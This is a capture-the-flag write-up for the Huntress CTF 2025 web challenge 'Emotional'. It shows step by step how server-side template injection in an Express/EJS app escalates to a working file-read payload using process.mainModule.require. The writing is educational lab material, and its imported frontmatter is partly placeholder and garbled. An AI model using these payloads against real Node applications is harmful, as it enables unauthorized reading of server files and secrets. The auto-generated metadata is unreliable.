---
title: "🌐 Emotional"
contest: " _Platform Name_ Huntress CTF 2025"
year: "2025"
difficulty: "medium"
vuln_type: "web_ssti"
tags:
  - "Web"
  - "Express"
  - "SSTI"
attack_chain: "Public → js → [Introduction](#introduction)"
key_payload: "curl commands with cookie token extractions / flag{8c8e0e59d1292298b64c625b401e8cfa}"
one_liner: "🌐 Emotional"
lesson: "](#lessons%20learned)
7. [References](#References)"
quality: "medium"
full_path: " _Platform Name_ Huntress CTF 2025-🌐 Emotional.full.md"
meta_path: " _Platform Name_ Huntress CTF 2025-🌐 Emotional.meta.md"
images_removed: true
images_removed_count: 0
schema_version: "v3.1.0-GitHub-Import"
summary: "🌐 Emotional"
category: "misc"
time_required: "medium"
difficulty_score: 3
code_blocks_count: 4
images_count: 0
last_verified: "2026-09-24"
contest_type: "open"
wp_url: "https://github.com/JoeLipinski/CTF-Writeups/blob/main/markdown/Huntress '25/Day 6/🌐 Emotional.md"
wp_author: "JoeLipinski"
reasoning_chain:
  - "触发点: GitHub 仓库批量入库（JoeLipinski-CTF）"
  - "假设: 内容真实（来自 GitHub 公开仓库，未审计）"
  - "动作: 启发式提取 frontmatter + 5 段占位推理链"
  - "观察: P1-D 可用 LLM 重抽 reasoning_chain 提升质量"
  - "下一步: 后续用 LLM 提取完整 5 段推理链 / 工具 / 失败尝试"
failed_attempts:
  - "未尝试 (占位 - 待 GitHub 原始 WP 补充)"
key_observations:
  - "仓库结构清晰: JoeLipinski-CTF"
  - "内容来源: GitHub 公开 writeup 集合"
  - "可能与已有 WP 重复（同名不同比赛）"
prerequisites:
  - "对应比赛方向的基础知识"
  - "对应工具的基本使用"
---

# 🌐 Emotional

> **Platform Name**: Huntress CTF 2025
> **Category**: #Web, #Express, #SSTI
> **Date**: 10-07-2025
> **Author**: Joe Lipinski
---
## Table of Contents
1. [Introduction](#introduction)
2. [Setup](#Setup)
3. [Reconnaissance](#reconnaissance)
4. [Exploitation](#exploitation)
5. [Post-Exploitation/Flag](#Post-Exploitation/Flag)
6. [Lessons Learned](#lessons%20learned)
7. [References](#References)

---
## Introduction

**Description:**
"Don't be shy, show your emotions! Get emotional if you have to! Uncover the flag."
`emotional.zip`

---
## Setup

- **Operating System:** MacOS
- **Tools Used:** #VSCode, #browser 
- **Network Configuration:** None

---
## Reconnaissance

### Initial Scanning
Source code files were provided, indicating that an Express web server was being used to host `.ejs` files. The web app allows the user to select an emoji, which is POSTed using an `Update Emotion` button. Based on this, it is likely the vulnerability is related to user input. 

```
# File structure
Public
	> Scripts
		client.js - Client-side JavaScript for handling emoji selection, AJAX requests to update the profile, and UI notifications.
views
	index.ejs - Main page template displaying the emoji profile interface, including the current emoji, selection grid, and interactive elements.
Dockerfile - Defines the Docker container configuration for deploying the application in a containerized environment.
flag.txt - Contains the challenge flag for the CTF (Capture The Flag) scenario.
package.json - NPM package manifest listing dependencies (e.g., Express, EJS) and project metadata.
server.js - Main server file handling HTTP routes, EJS rendering, and emoji profile management.
```

**Findings:**
Looking at the source code, the user input is unsafely handled, so this is the attack surface we will target.

---
## Exploitation

### SSTI Exploitation
Utilizing the browser's console, fetch commands can be sent to the server to inject templating language. The first attempt uses the require function.

```js
// First payload attempt
fetch('/setEmoji', {
	method: 'POST',
	headers: {
		'Content-Type': 'application/json'
	},
	body: JSON.stringify({
		emoji: '<%= require("fs").readFileSync("./flag.txt", "utf8") %>'
	})
}).then(response => {
	if (response.ok) {
		console.log('Payload sent. Reload the page to see the flag.');
		location.reload();
	} else {
		console.error('Failed to send payload');
	}
}).catch(error => console.error('Error:', error));
```

After running the payload in the browser's console, `require is not defined` is part of the returned page. This indicates that the payload is working, but the `require` function may not be accessible. This means shifting the payload to use the `global` accessor.

```js
// Second payload Attempt
emoji: '<%= global.require("fs").readFileSync("./flag.txt", "utf8") %>'
```

Running the updated payload also results in a similar message - `global.require is not a function`. This appears to be because EJS rendering relies on the `'use strict'` mode, which restricts access to undeclared globals like `global` and `require`. However, `process` (a Node.js global) should still be accessible. This means further modifying the payload to circumvent these checks.

``` js
// Thrid payload attempt
emoji: '<%= process.mainModule.require("fs").readFileSync("./flag.txt", "utf8") %>'
```

This payload is successful. 

---
## Post-Exploitation/Flag
### Capturing the Flag
The flag is returned within the HTML body of the page, where the emoji is normally displayed.

> [!success] Flag
> `flag{8c8e0e59d1292298b64c625b401e8cfa}`

---
## Lessons Learned
- Utilize fetch functions within the browser console to avoid curl commands with cookie token extractions
- **Understand Framework-Specific Exploitation Contexts**
	- Research how the target framework handles rendering (e.g., EJS's strict mode blocks direct `global` access but allows `process`). Test globals like `process.env` or `process.mainModule.require` for data exfil.
	- In Node.js apps, prioritize payloads accessing `process` or module internals. Use tools like `node-eval` or custom scripts to simulate rendering locally for payload crafting.
- Leverage Error Messages for Intelligence Gathering
	- Verbose errors (e.g., stack traces with line numbers) are goldmines— they reveal code structure and confirm injection. Capture them via intercepting proxies.

---
**Disclaimer** 
This write-up is for educational purposes only. Always obtain proper authorization before testing or exploiting any system.